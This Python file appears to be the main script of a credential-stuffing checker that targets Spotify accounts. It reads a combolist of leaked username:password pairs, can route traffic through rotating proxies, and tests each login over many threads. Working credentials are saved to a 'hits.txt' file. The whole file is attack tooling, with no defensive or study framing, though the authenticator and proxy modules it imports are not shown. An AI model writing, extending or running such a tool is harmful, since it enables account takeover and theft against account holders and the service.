import json
from concurrent.futures import ThreadPoolExecutor
from core.proxy_manager import ProxyManager
from core.file_handler import FileHandler
from core.authenticator import SpotifyAuthenticator

def process_account(account, auth):
    username, password = account.split(':', 1)
    status, details = auth.check(username, password)
    
    if status == "HIT":
        print(f"[VALID] {account}")
        FileHandler.write_result("data/results/hits.txt", account, details)
    elif status == "BAD":
        print(f"[INVALID] {account}")
        FileHandler.write_result("data/results/bad.txt", account)
    else:
        print(f"[RETRY] {account} - {details}")

def main():
    with open("config.json", "r") as f:
        config = json.load(f)
        
    proxy_mgr = ProxyManager("data/proxies.txt") if config["use_proxies"] else None
    auth = SpotifyAuthenticator(proxy_manager=proxy_mgr, timeout=config["timeout"])
    accounts = FileHandler.load_combo("data/combolist.txt")
    
    print(f"Loaded {len(accounts)} accounts. Starting verification loop...")
    
    with ThreadPoolExecutor(max_workers=config["threads"]) as executor:
        executor.map(lambda acc: process_account(acc, auth), accounts)

if __name__ == "__main__":
    main()